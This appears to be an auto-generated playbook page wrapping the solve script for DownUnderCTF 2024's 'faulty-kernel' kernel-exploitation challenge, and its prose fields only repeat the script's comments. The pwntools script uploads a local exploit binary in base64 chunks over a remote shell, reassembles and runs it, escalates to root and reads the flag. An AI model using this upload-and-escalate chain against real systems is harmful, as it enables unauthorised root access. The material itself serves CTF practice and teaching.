# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0A9047472A422408`
> Repository: downunderctf/Challenges_2024_Public
> Original path: pwn/faulty-kernel/solve/solve.py
> Source: https://github.com/downunderctf/Challenges_2024_Public/blob/f2797a33d8f5851508f37e854afceedf85eee8a3/pwn/faulty-kernel/solve/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Challenges 2024 Public
**Difficulty:** 

## Description

!/usr/bin/env python3 open exploit and compress send exploit to server unzip exploit and clean up run exploit and read flag

## Concept

!/usr/bin/env python3 open exploit and compress send exploit to server unzip exploit and clean up run exploit and read flag

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 open exploit and compress send exploit to server unzip exploit and clean up run exploit and read flag

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
#!/usr/bin/env python3

from pwn import *
from base64 import b64encode
import gzip

context.log_level = 'debug'

r = remote('0.0.0.0', 1337)
r.writelineafter(b'$', b'cd /home/ctf')

# open exploit and compress
expl = open('./exploit-musl', 'rb').read()
expl = b64encode(gzip.compress(expl)).decode()
data = [expl[i:i+128] for i in range(0, len(expl), 128)]

# send exploit to server
for i, chunk in enumerate(data):
    r.writeline(f'echo -n {chunk} | base64 -d > expl.{i:04}'.encode())

# unzip exploit and clean up
r.writeline(b'cat expl* > exploit.gz && rm expl.*')
r.writeline(b'gzip -d exploit.gz')

# run exploit and read flag
r.writeline(b'chmod +x exploit && ./exploit')
r.writeline(b'su root')
r.writeline(b'cat /flag.txt')

r.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `downunderctf/Challenges_2024_Public`
- Path: `pwn/faulty-kernel/solve/solve.py`
- Commit: `f2797a33d8f5851508f37e854afceedf85eee8a3`
- URL: https://github.com/downunderctf/Challenges_2024_Public/blob/f2797a33d8f5851508f37e854afceedf85eee8a3/pwn/faulty-kernel/solve/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
